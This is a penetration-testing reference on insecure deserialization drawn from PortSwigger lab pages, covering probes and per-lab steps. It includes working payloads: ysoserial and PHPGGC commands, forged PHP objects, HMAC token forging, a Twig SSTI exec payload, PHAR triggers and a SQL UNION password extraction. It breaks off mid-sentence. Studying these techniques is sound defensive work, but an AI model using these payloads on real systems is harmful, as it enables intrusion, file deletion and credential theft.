# Insecure Deserialization

> Reference only. Distilled from PortSwigger Web Security Academy learning
> pages. This file never grants authorization for any target. No PortSwigger
> account was created and no lab was attempted, solved, or submitted while
> producing it. Test only systems you own or are explicitly authorized to test.

## Sources — official topic page URL(s) + date read (2026-11-14).

Date read: 2026-11-14. All URLs below are official PortSwigger Web Security
Academy pages, found via web search and read with a text fetch (see Coverage
for the two fetches that failed with a rate limit).

Topic and theory pages:

- Topic page: https://portswigger.net/web-security/deserialization/
- Exploiting page: https://portswigger.net/web-security/deserialization/exploiting

Lab pages (one per lab, in PortSwigger order):

1. https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-modifying-serialized-objects
2. https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-modifying-serialized-data-types
3. https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-using-application-functionality-to-exploit-insecure-deserialization
4. https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-arbitrary-object-injection-in-php
5. https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-exploiting-java-deserialization-with-apache-commons
6. https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-exploiting-php-deserialization-with-a-pre-built-gadget-chain
7. https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-exploiting-ruby-deserialization-using-a-documented-gadget-chain
8. https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-developing-a-custom-gadget-chain-for-java-deserialization
9. https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-developing-a-custom-gadget-chain-for-php-deserialization
10. https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-using-phar-deserialization-to-deploy-a-custom-gadget-chain

## When and where to test — features/parameters/contexts, when each test applies.

Core idea (PortSwigger's framing, paraphrased): serialization flattens an
object — including its state and all attributes, private fields included —
into a byte stream so it can be stored or transmitted; deserialization
rebuilds a working copy in the same state. The vulnerability exists whenever
a site deserializes data the user can control. The attacker can then alter
the object's state, its data types, or even its class. Deserialization does
not normally check that the incoming object is of the expected class, so
objects of any class available to the site get instantiated — hence the
alternative name "object injection". Many attacks finish during
deserialization itself, before the site's own logic ever touches the object,
so checks applied after deserialization are frequently too late, and
strongly typed languages are not immune.

Where to look — audit every piece of data entering the site, not just
obvious parameters:

- Session cookies. Every PortSwigger lab in this topic uses a
  serialization-based session mechanism: the session cookie holds the
  serialized object. Always decode cookies (URL-decode, then Base64-decode)
  and inspect them.
- Hidden form fields, URL/body parameters, and headers carrying opaque,
  encoded blobs.
- Uploaded files — relevant to the PHAR lane (Lab 10): an avatar/image
  upload can smuggle a PHAR whose metadata is deserialized later.
- Anywhere a token is a signed/encoded blob: a signature does not remove the
  lane — check whether the signing key leaks anywhere (Lab 6) and whether
  the signature is actually verified before deserialization.
- White-box: source code. In PHP, search for `unserialize()`; in Java, note
  any `readObject()` usage and any class implementing
  `java.io.Serializable`. In Ruby, look for Marshal load paths behind
  session handling.

When each test applies:

- Attribute modification (Lab 1): applies whenever you can decode a
  serialized object that carries a trust-relevant field (role/admin flag,
  username, token, file path) and re-submit a changed copy that the site
  still accepts. First test on any serialized blob.
- Data-type modification (Lab 2): applies to PHP targets where application
  logic compares deserialized values loosely. Version-gated: the integer-`0`
  bypass relies on PHP 7.x-and-earlier comparison behaviour and does not
  work on PHP 8+. Always determine the PHP version before relying on it.
- Application-functionality abuse (Lab 3): applies when site features act on
  data taken from the deserialized object (delete-account flows that delete
  a stored file path, and similar). Map which features consume which
  deserialized attributes.
- Arbitrary object injection (Lab 4): applies when you have (or can obtain)
  source access revealing classes with dangerous magic methods. Needs the
  backup-file / source-disclosure checks below.
- Pre-built gadget chains (Labs 5, 6): applies black-box when the target
  stack includes a library with a known chain (Apache Commons Collections
  for Java via ysoserial; Symfony and similar for PHP via PHPGGC). No source
  access needed; some trial and error over chains is expected.
- Documented gadget chains (Lab 7): applies when no dedicated chain tool
  covers the target framework (Ruby on Rails in the lab) but a published
  exploit for that framework exists and can be adapted.
- Custom gadget chains (Labs 8, 9): applies when pre-built/documented
  chains fail and you have source access. This is the deep lane: trace from
  a deserialization magic method through invoked methods to a dangerous
  sink, then build the exact object graph.
- PHAR deserialization (Lab 10): applies to PHP targets with a file upload
  plus any filesystem operation reachable with a `phar://` path — even when
  the site never calls `unserialize()` directly.
- Secondary-vulnerability chaining (Lab 8): applies when a magic method
  feeds a deserialized attribute into another dangerous operation (SQL in
  the lab). Treat every deserialized attribute as input to every other
  vulnerability class, not only to code execution.

Supporting recon that feeds all lanes (all taught on the official pages):

- Editor backup files: append `~` to a filename (e.g. `CustomTemplate.php~`,
  `.php~`) to retrieve editor-generated backup source. Also try requesting
  referenced source files directly (`/libs/...`, `/cgi-bin/...`,
  `/backup/*.java`) and browsing directory indexes (`/cgi-bin`, `/backup`).
- Error messages: corrupting a serialized object or breaking a signature
  can leak the framework and version (Symfony 4.3.6 in Lab 6), the database
  type (Postgres in Lab 8), and reflected input useful for error-based
  extraction.
- Developer comments and debug endpoints: comments can disclose debug files
  (`/cgi-bin/phpinfo.php` in Lab 6); a phpinfo-style leak can expose the
  signing secret (`SECRET_KEY`) needed to forge signed tokens.
- Site map / referenced files: the labs repeatedly surface the next clue
  from files the site itself references. Crawl and inventory every
  referenced script, library, and backup path before concluding a lane is
  closed.

## Detection probes — ordered minimal-to-deep probes with expected signals (serialized-format identification, type-juggling/error signals, magic-method triggers).

Work in order. Stop and record evidence at the first probe that confirms
deserialization of attacker-controlled data; deeper probes are for proving
impact, not for re-proving the entry point.

1. Passive format identification (no tampering). Collect every cookie,
   parameter, hidden field, and header value. URL-decode, then Base64-decode
   each opaque blob and look for a known serialization format.
   - PHP: mostly human-readable string format; type letters plus length
     numbers, e.g. an object opens `O:<len>:"ClassName":<count>:{...}` with
     entries like `s:6:"carlos"` and `b:1`. Native methods are `serialize()`
     / `unserialize()`.
   - Java: binary; serialized objects always start with the same bytes,
     `ac ed` in hex, `rO0` in Base64. Any class implementing
     `java.io.Serializable` can be serialized; `readObject()` reads and
     deserializes from an `InputStream`.
   - Ruby: the lab session cookie holds a serialized ("marshaled") Ruby
     object. The fetched official pages do not state Ruby Marshal magic
     bytes — do not rely on a fingerprint the official material does not
     give; identify it from context (Rails session cookie, Marshal
     behaviour) and from the documented-gadget source.
   - Signal: a decoded blob parses as one of the above formats. In Burp
     Suite Professional, Burp Scanner flags HTTP messages that appear to
     contain serialized objects.
2. White-box confirmation (only with source access). Search PHP code for
   `unserialize()`; search Java code for `readObject()` and `Serializable`
   classes; check which classes define deserialization magic methods (PHP
   `__wakeup()`, Java custom `readObject()`). Signal: user-controlled input
   reaches one of these sinks.
3. Benign round-trip. Decode the blob, re-encode it byte-identical (same
   Base64 + URL encoding), resubmit. Signal: the site accepts it and behaves
   as before — you control the bytes that get deserialized and your encoding
   pipeline is correct. If it rejects even an identical re-encoding, a
   signature/integrity check or an encoding detail is in play — investigate
   that before tampering (see probe 7).
4. Harmless attribute flip on your own object. Change one low-risk value
   you own (e.g. a boolean flag, a display name of the same length) while
   preserving a valid object — updating every length indicator you disturb —
   and resubmit. Signal: the site's behaviour or rendered output reflects
   the changed value, proving the deserialized object drives logic. A
   boolean flip needs no length change; any string change must update its
   length prefix or the object corrupts and deserialization fails.
5. Corruption / error-signal probe. Deliberately break the object (wrong
   length, truncated stream, wrong type label) and read the error.
   Signals: framework/library/version disclosure; deserialization exception
   naming (e.g. a serialization exception wrapping a database error);
   reflected input in the error (useful later for error-based extraction).
   Absence of a verbose error is not a negative — move to out-of-band
   probes.
6. Type-juggling probe (PHP only, version-gated). Where logic compares a
   deserialized credential/token, change the value's type: replace a string
   token with integer `0` (drop the quotes, change the type label `s` to
   `i`). Signal on PHP 7.x and earlier: a loose (`==`) comparison against a
   stored string that does not start with a number evaluates true, bypassing
   the check. On PHP 8+ this specific comparison is false — a negative here
   on PHP 8 proves nothing about the underlying deserialization. The
   numeric-prefix behaviour (`5 == "5 of something"`) still holds on PHP 8.
7. Signature/integrity probe. Modify a signed token and resubmit. Signal: an
   exception about the signature no longer matching confirms a signature
   exists — the lane is now key recovery (debug endpoints, phpinfo leaks,
   comments, error disclosure), not direct tampering. If no signature error
   appears and the change takes effect, the token is unsigned.
8. Out-of-band detection gadgets (Java). Before any exploit chain, use a
   detection-only chain to prove deserialization happened:
   - `URLDNS` (ysoserial): triggers a DNS lookup for a supplied URL. Needs
     no specific vulnerable library on the target and works on any known
     Java version — the most universal detection chain. Signal: a DNS
     interaction arrives at your Collaborator/listener.
   - `JRMPClient` (ysoserial): makes the server attempt a TCP connection to
     a supplied raw IP address (hostname not accepted). Useful where
     outbound traffic including DNS is firewalled: send one payload with a
     local IP and one with a firewalled external IP. Signal: immediate
     response for the local address but a delayed/hanging response for the
     external one indicates the server tried to connect.
9. Magic-method trigger probe (needs source knowledge). Inject an object of
   a class whose magic method has an observable, harmless side effect on
   data you own (e.g. a destructor that unlinks a path you control — point
   it at your own test file only). Signals: the side effect occurs without
   you invoking any feature (magic methods fire automatically, during or at
   the end of deserialization), or an exception from the unexpected class
   after the side effect already happened. Remember: an exception from a
   wrong-class object does not mean the attack failed — damage is often done
   before deserialization finishes.
10. Pre-built chain trial (black-box). With a detection probe positive, try
    chains matching the fingerprinted stack (ysoserial for Java,
    e.g. `CommonsCollections4` where Apache Commons Collections is present;
    PHPGGC for PHP, e.g. a Symfony chain matching the disclosed framework
    version), starting with a harmless proof command. Signal: the proof
    effect occurs. Expect trial and error across chains.
11. Documented-chain adaptation (Ruby / un-tooled frameworks). Search for a
    published gadget-chain exploit for the target framework, adapt its
    command and output encoding, generate the object with the framework's
    own serializer, and submit. Signal: same as probe 10.
12. Custom-chain construction (source required). Trace from a kick-off
    magic method through each invoked method, tracking which values you
    control, until you reach a dangerous sink or a dead end. Build the
    object graph the source declares. For binary formats, generate the
    object with a small program in the target language rather than editing
    bytes by hand; for minor edits to an existing binary object, a tool
    that fixes offsets/lengths automatically (Hackvertor, per PortSwigger)
    saves effort.
13. PHAR trigger probe (PHP, upload + file operation). Upload a polyglot
    file (valid image + PHAR) as your own avatar/upload, then request the
    file through a `phar://` path in a parameter that reaches a filesystem
    method. Even innocuous-looking methods such as `file_exists()` trigger
    implicit deserialization of PHAR metadata. Signal: the gadget in the
    PHAR metadata fires (`__wakeup()` / `__destruct()` reachable this way).
14. Secondary-vulnerability probe. Where a magic method passes a
    deserialized attribute into SQL, a template engine, or another sink,
    probe that sink through the attribute (e.g. a single quote in the
    attribute producing a database error). Signal: errors/behaviour of the
    secondary vulnerability class, reached entirely through deserialization.

## Test cases — one numbered entry per lab: lab name + level + technique taught + steps + key payload(s). Cover EVERY lab.

Lab objectives below are the labs' own goals (delete another user's file or
account inside the deliberately vulnerable lab). In real authorized testing,
substitute the harmless proofs in "Safe-testing notes" — do not copy the
destructive lab objectives onto a real target.

### 1. Modifying serialized objects — Apprentice — modifying object attributes

Technique taught: decode a serialized PHP session object, flip a trusted
boolean attribute, re-encode, and gain the privilege the attribute gates.
The entry-level demonstration that object state persisted client-side is
trusted without any authenticity check.

Steps (from the official lab page):

1. Log in with your own lab credentials. Find the post-login
   `GET /my-account` request; its session cookie looks URL- and
   Base64-encoded.
2. Inspect the cookie decoded (Burp Inspector). It is a serialized PHP
   object; the `admin` attribute holds `b:0` (boolean false). Send the
   request to Repeater.
3. In Repeater, change the `admin` attribute value to `b:1` and apply
   changes so the modified object is automatically re-encoded into the
   request.
4. Send. The response now links to the admin panel at `/admin`, showing
   admin privileges.
5. Request `/admin`, then use the delete link for the target user
   (`/admin/delete?username=carlos`) to complete the lab objective.

Key payload(s):

- Original object shape:
  `O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:0;}`
- Modified object shape:
  `O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:1;}`
- No length update needed: only a boolean value changed.

### 2. Modifying serialized data types — Practitioner — data-type manipulation + PHP loose comparison

Technique taught: deserialization preserves data types, so a string field
can be replaced with a different type. Combined with PHP's loose comparison
operator (`==`), an integer `0` token compares equal to a stored string
token on PHP 7.x and earlier, bypassing authentication. The lab explicitly
assumes PHP 7.x-and-earlier behaviour.

Steps (from the official lab page):

1. Log in with your own credentials. Open the post-login `GET /my-account`
   request, reveal the serialized PHP object in the session cookie via the
   Inspector, and send the request to Repeater.
2. Modify the cookie in the Inspector:
   - update the `username` length to `13`;
   - change the username to `administrator`;
   - change the access token to the integer `0`, removing the surrounding
     double-quotes;
   - change the token's type label from `s` to `i`.
3. Apply changes (automatic re-encoding), send, and confirm the response
   links to `/admin` as the `administrator` user.
4. Request `/admin`, then `/admin/delete?username=carlos` to complete the
   lab objective.

Key payload(s):

- `O:4:"User":2:{s:8:"username";s:13:"administrator";s:12:"access_token";i:0;}`
- Underlying comparisons taught on the theory page: `5 == "5"` is true;
  `5 == "5 of something"` is treated as `5 == 5`; on PHP 7.x and earlier,
  `0 == "Example string"` is true because the string is treated as integer
  `0`. On PHP 8+, `0 == "Example string"` is false, while the
  numeric-prefix behaviour is unchanged.

### 3. Using application functionality to exploit insecure deserialization — Practitioner — passing malicious data into dangerous site functionality

Technique taught: no gadget chain is needed when a normal site feature
performs a dangerous operation on data taken from the deserialized object.
Change the stored file path, then invoke the feature yourself; the feature
does the damage.

Steps (from the official lab page):

1. Log in to your own account. On "My account", note the delete-account
   option, which sends `POST /my-account/delete`.
2. Send a request containing the session cookie to Repeater.
3. Study the cookie in the Inspector: the serialized object has an
   `avatar_link` attribute holding the file path to your avatar.
4. Edit the serialized data so `avatar_link` points at the target file,
   updating the length indicator.
5. Apply changes (automatic re-encoding).
6. Change the request line to `POST /my-account/delete` and send. Your
   account is deleted along with the file at the substituted path.

Key payload(s):

- Modified attribute: `s:11:"avatar_link";s:23:"/home/carlos/morale.txt"`
- The length `23` must match the new path string exactly.

### 4. Arbitrary object injection in PHP — Practitioner — injecting an unexpected class to fire a magic method

Technique taught: deserialization instantiates any available class, not
just the expected one. With source access (via an editor backup file), find
a class whose `__destruct()` magic method performs a dangerous operation on
a controllable attribute, then inject an object of that class. The
destructor fires automatically — no feature invocation needed.

Steps (from the official lab page):

1. Log in to your own account; note the session cookie holds a serialized
   PHP object.
2. From the site map, note the site references `/libs/CustomTemplate.php`
   and send it to Repeater.
3. Read the source by appending a tilde (`~`) to the filename
   (`CustomTemplate.php~`) — the lab hint: editor-generated backup files can
   disclose source this way.
4. In the source, note the `CustomTemplate` class has a `__destruct()`
   magic method that calls `unlink()` on the `lock_file_path` attribute,
   deleting the file at that path.
5. In Decoder, build a `CustomTemplate` object with `lock_file_path` set to
   the target path, using correct type labels and length indicators.
6. Base64- and URL-encode the object.
7. Replace the session cookie in Repeater with the encoded object and send.
   `__destruct()` fires automatically and deletes the file.

Key payload(s):

- `O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}`
- Source-recovery probe: `GET /libs/CustomTemplate.php~`

### 5. Exploiting Java deserialization with Apache Commons — Practitioner — pre-built gadget chain via ysoserial (black-box)

Technique taught: without source access, exploit a Java deserialization
entry point using a pre-built gadget chain for a library the target loads
(Apache Commons Collections). The ysoserial tool generates the malicious
serialized object for a chosen chain and command.

Steps (from the official lab page):

1. Log in to your own account; observe the session cookie holds a serialized
   Java object. Send a request with the cookie to Repeater.
2. Download ysoserial and generate a Base64-encoded serialized object with
   the `CommonsCollections4` chain and the lab command (see payloads; the
   Java 16+ form needs `--add-opens` flags).
3. In Repeater, replace the session cookie with the generated value, select
   the whole cookie, and URL-encode it.
4. Send the request to complete the lab objective.

Key payload(s):

- Java 15 and below:
  `java -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64`
- Java 16 and above:
  `java --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED --add-opens=java.base/java.net=ALL-UNNAMED --add-opens=java.base/java.util=ALL-UNNAMED -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64`

### 6. Exploiting PHP deserialization with a pre-built gadget chain — Practitioner — PHPGGC chain + forged HMAC signature via leaked secret

Technique taught: a signed serialized token is only as safe as its signing
key. Fingerprint the framework from an error message, recover the secret
from a debug-file leak, generate a gadget-chain object with PHPGGC, then
re-sign the forged token with the leaked key so the signature check passes.

Steps (from the official lab page):

1. Log in and send a request with the session cookie to Repeater; highlight
   the cookie and inspect it in the Inspector panel.
2. Note the cookie holds a Base64-encoded token signed with a SHA-1 HMAC.
3. Copy the decoded cookie into Decoder; Base64-decode the token to reveal
   a serialized PHP object.
4. Observe that sending a modified cookie raises an exception because the
   digital signature no longer matches — but also note two leaks: a
   developer comment disclosing a debug file at `/cgi-bin/phpinfo.php`, and
   an error message revealing the site uses Symfony 4.3.6.
5. Request `/cgi-bin/phpinfo.php` and record the leaked `SECRET_KEY`
   environment variable.
6. Run PHPGGC to generate a Base64-encoded serialized object exploiting an
   RCE gadget chain in Symfony (see payloads).
7. Build a valid cookie: place the PHPGGC object in the token and sign it
   with the leaked key using the HMAC-SHA1 construction shown in the
   payloads.
8. Replace the session cookie in Repeater with the forged signed cookie and
   send to complete the lab objective.

Key payload(s):

- `./phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64`
- Signing construction (PHP, values substituted before running):
  `$cookie = urlencode('{"token":"' . $object . '","sig_hmac_sha1":"' . hash_hmac('sha1', $object, $secretKey) . '"}');`
  where `$object` is the PHPGGC output and `$secretKey` is the leaked key.
- Leak targets: developer comment pointing at `/cgi-bin/phpinfo.php`;
  framework/version disclosure in the signature-mismatch error.

### 7. Exploiting Ruby deserialization using a documented gadget chain — Practitioner — adapting a published Ruby gadget chain

Technique taught: when no chain-generation tool covers the target
framework, find a documented exploit for that framework, adapt its command
and output format, generate the serialized object with the exploit's own
script, and submit it. Adapting a documented chain is far less work than
building one from scratch and needs only basic familiarity with the
language and framework.

Steps (from the official lab page):

1. Log in to your own account; note the session cookie holds a serialized
   ("marshaled") Ruby object. Send a request with the cookie to Repeater.
2. Find the published `Universal Deserialisation Gadget for Ruby 2.x-3.x`
   by `vakzz` on `devcraft.io` and copy its final payload-generation script.
3. Modify the script: change the executed command from `id` to the lab
   command, and replace the final two lines with
   `puts Base64.encode64(payload)` so the payload is emitted in the format
   the lab needs.
4. Run the script and copy the resulting Base64-encoded object.
5. In Repeater, replace the session cookie with the generated object, URL
   encode it, and send to complete the lab objective.

Key payload(s):

- Adaptation 1: command `id` → `rm /home/carlos/morale.txt` (lab objective;
  substitute a harmless proof on a real target).
- Adaptation 2: final output lines → `puts Base64.encode64(payload)`.
- The chain itself is the published gadget — the lab teaches adaptation,
  not chain construction. The fetched official page does not reproduce the
  gadget's code; consult the documented source named above.

### 8. Developing a custom gadget chain for Java deserialization — Expert — source-driven custom chain reaching a secondary SQL injection

Technique taught: build your own exploit from leaked source. A custom
`readObject()` magic method feeds a deserialized attribute into a SQL
statement, turning deserialization into SQL injection. Generate objects
with a small Java program (or edit the binary stream with Hackvertor), then
run a normal error-based UNION attack through the deserialized attribute to
extract the administrator password.

Steps (from the official lab page):

Identify the vulnerability:

1. Log in to your own account; note the session cookie holds a serialized
   Java object.
2. From the site map, note the site references `/backup/AccessTokenUser.java`
   and request it successfully in Repeater.
3. Go up to the `/backup` directory and find `ProductTemplate.java`.
4. Note that `ProductTemplate.readObject()` passes the template's `id`
   attribute into a SQL statement.
5. From the leaked source, write a small Java program that instantiates a
   `ProductTemplate` with an arbitrary ID, serializes it, and Base64-encodes
   it. (PortSwigger also provides a ready-to-use program whose
   `"your-payload-here"` string in `Main.java` is the only edit needed.)
6. Generate a `ProductTemplate` with `id` set to a single apostrophe `'`,
   submit it as the session cookie, and read the error: it confirms
   Postgres-based SQL injection via the deserialized object.

Extract the password:

7. Test further payloads either by editing/recompiling/rerunning the Java
   program each time, or faster with the Hackvertor extension: paste the
   raw serialized object into Repeater with tags that update offsets and
   Base64-encode automatically (also Intruder-compatible).
8. Enumerate the column count (8 in the lab), determine column data types
   (columns 4, 5, and 6 do not expect strings; the error reflects the
   entered string), and list database contents (a `users` table with a
   `password` column).
9. Run an error-based UNION payload that casts the password to numeric so
   the exception displays it (see payloads).
10. Log in as `administrator` with the extracted password, open the admin
    panel, and delete `carlos`.

Key payload(s):

- Probe `id` value: `'`
- Error-based extraction:
  `' UNION SELECT NULL, NULL, NULL, CAST(password AS numeric), NULL, NULL, NULL, NULL FROM users--`
- Hackvertor template (Base64-encoded on the lab page to avoid copy/paste
  issues; decoded form):
  `<@base64>...sr#data.productcatalog.ProductTemplate...<@from_charcode><@get_len/></@from_charcode>YOUR-PAYLOAD-HERE<@set_len><@length>YOUR-PAYLOAD-HERE</@length></@set_len></@base64>`
  Replace both `YOUR-PAYLOAD-HERE` occurrences with the payload; leave the
  rest untouched.
- Source-recovery targets: `/backup/AccessTokenUser.java`,
  `/backup/ProductTemplate.java`.

### 9. Developing a custom gadget chain for PHP deserialization — Expert — source-driven custom PHP gadget chain to code execution

Technique taught: trace a gadget chain through application source from a
`__wakeup()` kick-off gadget, through an object-property read that triggers
`__get()`, into `call_user_func()` as the sink — then hand-build the nested
serialized object that wires those classes together with attacker-chosen
values.

Steps (from the official lab page):

1. Log in to your own account; note the session cookie holds a serialized
   PHP object. Note the site references `/cgi-bin/libs/CustomTemplate.php`
   and obtain its source via the `.php~` backup extension.
2. In the source, note `CustomTemplate`'s `__wakeup()` magic method creates
   a new `Product` using the `CustomTemplate`'s `default_desc_type` and
   `desc`.
3. Note the `DefaultMap` class has a `__get()` magic method, invoked when
   reading an attribute that does not exist on the object. It calls
   `call_user_func()`, executing whatever function is stored in
   `DefaultMap->callback`, applied to `$name` (the requested non-existent
   attribute).
4. Wire the chain: a `CustomTemplate` whose `default_desc_type` is the
   command string and whose `desc` is a `DefaultMap` whose `callback` is
   `exec`. Following the data flow, the `Product` constructor tries to fetch
   `default_desc_type` from the `DefaultMap`; the attribute does not exist,
   so `__get()` invokes `exec()` on the command string.
5. Base64- and URL-encode the nested serialized object and submit it via
   the session cookie.

Key payload(s):

- Chain wiring:
  `CustomTemplate->default_desc_type = "rm /home/carlos/morale.txt"`;
  `CustomTemplate->desc = DefaultMap`;
  `DefaultMap->callback = "exec"`
- Full object:
  `O:14:"CustomTemplate":2:{s:17:"default_desc_type";s:26:"rm /home/carlos/morale.txt";s:4:"desc";O:10:"DefaultMap":1:{s:8:"callback";s:4:"exec";}}`
- Source-recovery probe: `/cgi-bin/libs/CustomTemplate.php~`

### 10. Using PHAR deserialization to deploy a custom gadget chain — Expert — PHAR polyglot + `phar://` trigger + SSTI sink

Technique taught: in PHP, deserialization can be triggered without any
`unserialize()` call. PHAR manifest metadata is serialized; any filesystem
operation on a `phar://` stream implicitly deserializes it. Upload a
PHAR-JPG polyglot through an image upload, force the site to access it via
`phar://`, and kick off a custom gadget chain whose sink is a Twig
server-side template injection payload.

Note on naming: the task brief listed this lab as "Exploiting PHAR
deserialization with a custom gadget chain". The official page title
verified on 2026-11-14 is "Using PHAR deserialization to deploy a custom
gadget chain". Same lab; the brief's name is a paraphrase.

Steps (from the official lab page):

1. Note the avatar-upload feature accepts only `JPG` images. Upload a valid
   `JPG` avatar; it loads via `GET /cgi-bin/avatar.php?avatar=wiener`.
2. Request `GET /cgi-bin` in Repeater to find an index listing `Blog.php`
   and `CustomTemplate.php`; obtain both sources with the `.php~` backup
   extension.
3. Study the source and identify the gadget chain involving `Blog->desc`
   and `CustomTemplate->lockFilePath`.
4. Note `file_exists()` is called on the `lockFilePath` attribute — a
   filesystem method reachable with a stream wrapper.
5. Note the site uses the Twig template engine: deserialization can deliver
   an SSTI payload. Adapt a documented Twig RCE SSTI payload to the lab
   objective (see payloads).
6. Write PHP that builds a `CustomTemplate` holding a `Blog` whose `desc`
   is the SSTI payload (see payloads).
7. Package it as a PHAR-JPG polyglot (search "phar jpg polyglot" for
   scripts, or use PortSwigger's ready-made one linked from the lab page).
8. Upload the polyglot as your avatar.
9. In Repeater, change the request to load the avatar through the `phar://`
   stream: `GET /cgi-bin/avatar.php?avatar=phar://wiener`.
10. Send the request to complete the lab objective.

Key payload(s):

- Twig SSTI payload:
  `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}`
- Object-building PHP (classes stubbed, then wired):
  `$object = new CustomTemplate; $blog = new Blog; $blog->desc = '<SSTI payload above>'; $blog->user = 'user'; $object->template_file_path = $blog;`
- Trigger: `GET /cgi-bin/avatar.php?avatar=phar://wiener`
- Source-recovery probes: `GET /cgi-bin`, `Blog.php~`, `CustomTemplate.php~`

## Bypass library — grouped by language/format: deserialization format tricks (PHP serialize format, Java serialized streams, Ruby Marshal, JSON type confusion, PHAR triggers, gadget-chain concepts per language).

### PHP serialize format

- Structure: type letter + length/value markers. From the official
  examples: `O:<class-name-length>:"ClassName":<attribute-count>:{...}`;
  string `s:<len>:"<value>";`; boolean `b:0;` / `b:1;`; integer `i:<n>;`.
  Attribute keys are themselves length-prefixed strings.
- Length discipline: every string change must update its length indicator,
  and every type change must update its type label (and quoting: integers
  carry no quotes). A corrupt object is not deserialized at all. Boolean
  flips and same-length string swaps need no length fix.
- Two construction routes: edit the byte stream directly (practical for
  this readable format), or write a short PHP script that builds and
  serializes the object (better for nested graphs like Lab 9).
- Encoding discipline: lab cookies are Base64-encoded, then URL-encoded.
  Re-apply both encodings in the same order after editing; Burp's Inspector
  "Apply changes" does this automatically.
- Loose-comparison type juggling (see Lab 2): only the type-preserving
  nature of deserialization makes the integer-`0` substitution possible —
  the same `0` fetched straight from a request would arrive as a string and
  the bypass would fail. PHP 7.x and earlier: `0 == "<non-numeric string>"`
  is true. PHP 8+: false. Numeric-prefix strings still convert on all
  versions (`5 == "5 of something"`).
- Magic methods taught on the official pages:
  - `__wakeup()` — invoked by `unserialize()` during deserialization.
    Kick-off gadget in Lab 9 (creates a `Product` from attacker-controlled
    attributes).
  - `__destruct()` — invoked when the object is destroyed / at script end.
    Sink-adjacent gadget in Lab 4 (`unlink()` on a controlled path); also
    reachable via PHAR deserialization.
  - `__get()` — invoked when reading a non-existent attribute. Middle
    gadget in Lab 9 (routes into `call_user_func()` with a controlled
    callback).
  - `__construct()` — mentioned as the familiar instantiation-time magic
    method; constructors are not the deserialization entry point, but
    constructor code reached from a magic method (the `Product`
    constructor in Lab 9) is part of the chain.
  - `call_user_func()` as a sink: executes any function named by a
    controlled attribute.
- Other PHP magic methods (`__toString`, `__call`, `__sleep`,
  `__unserialize`, etc.) are NOT covered on the fetched official pages.
  Do not attribute them to PortSwigger's material; if a target's source
  uses them, analyse them from the source itself.
- Signed tokens: a SHA-1 HMAC signature over the Base64 token (Lab 6)
  blocks naive tampering, but the bypass is key recovery, not cryptography:
  phpinfo/debug leaks, developer comments, and error disclosure. Once the
  key is known, forge the token and re-sign with `hash_hmac('sha1', ...)`.
  Prevention note from the topic page: integrity checks must run BEFORE
  deserialization begins, or they are of little use.

### Java serialized streams

- Fingerprint: binary stream always beginning with bytes `ac ed` in hex,
  `rO0` in Base64.
- Entry points: any class implementing `java.io.Serializable`;
  `ObjectInputStream.readObject()` reads/deserializes. A class may declare
  its own `readObject()` with the exact signature
  `private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException`,
  which then acts as a magic method invoked during deserialization and lets
  the class control its own field deserialization.
- Editing binary streams: minor edits can be made on the bytes, but
  significant changes (a whole new object) quickly become impractical —
  write a small Java program that instantiates, serializes, and
  Base64-encodes the object (Lab 8). For iterating many payloads through
  one object shape, use Hackvertor tags that update offsets/lengths and
  Base64-encode automatically.
- Pre-built chains: ysoserial. Pick a chain for a library the target uses,
  supply the command, and it emits the serialized object. Expect trial and
  error. Java 16+ requires the four `--add-opens` flags (see Lab 5
  payloads); Java 15 and below needs none.
- Detection-only chains: `URLDNS` (DNS lookup, no library dependency, any
  Java version — most universal) and `JRMPClient` (TCP connect to a raw IP;
  timing differential detects firewalled outbound attempts). Use these to
  prove deserialization before running exploit chains.
- Custom chains: start from a `readObject()` kick-off gadget in leaked
  source, follow invoked methods while tracking controlled values, and
  watch for secondary vulnerabilities — in Lab 8 the sink is SQL injection
  through the `id` attribute, exploited with ordinary UNION/error-based
  technique once the object carries the payload.

### Ruby Marshal

- What the official pages teach: Ruby serialization is called marshalling;
  session cookies can hold marshaled Ruby objects; Rails apps may be
  exploitable via documented gadget chains; the working method is to find a
  published chain, adapt its command and output encoding
  (`puts Base64.encode64(payload)`), generate with the exploit script, and
  submit Base64- + URL-encoded in the cookie.
- What the official pages do NOT teach (gap): Marshal wire-format bytes,
  `Marshal.dump`/`Marshal.load` call-level detail, and the gadget's
  internal classes are not described on the fetched PortSwigger pages —
  the lab delegates that detail to the documented exploit source
  (vakzz's Universal Deserialisation Gadget for Ruby 2.x–3.x on
  devcraft.io). Do not present third-party Marshal format lore as
  PortSwigger-taught; verify format details against the documented source
  when you need them.

### JSON type confusion

- Not taught as a JSON technique on the fetched official pages. The only
  type-confusion material is the PHP loose-comparison / data-type
  substitution described under Lab 2 and the PHP section above. There is no
  PortSwigger deserialization content in this topic about JSON parsers,
  `@type`/`$type` auto-typing, or Jackson/Fastjson-style gadget
  activation. Recorded as a gap, not invented here.

### .NET deserialization

- Not covered on the fetched official pages. No .NET format, class, tool,
  or lab appears in the topic page, the exploiting page, or any of the 10
  lab pages. Recorded as a gap, not invented here.

### PHAR triggers (PHP)

- Mechanism: PHAR manifest files contain serialized metadata. Performing
  ANY filesystem operation on a `phar://` stream implicitly deserializes
  that metadata — no `unserialize()` call is needed in the application.
- Reachable sinks: obviously dangerous methods (`include()`, `fopen()`) are
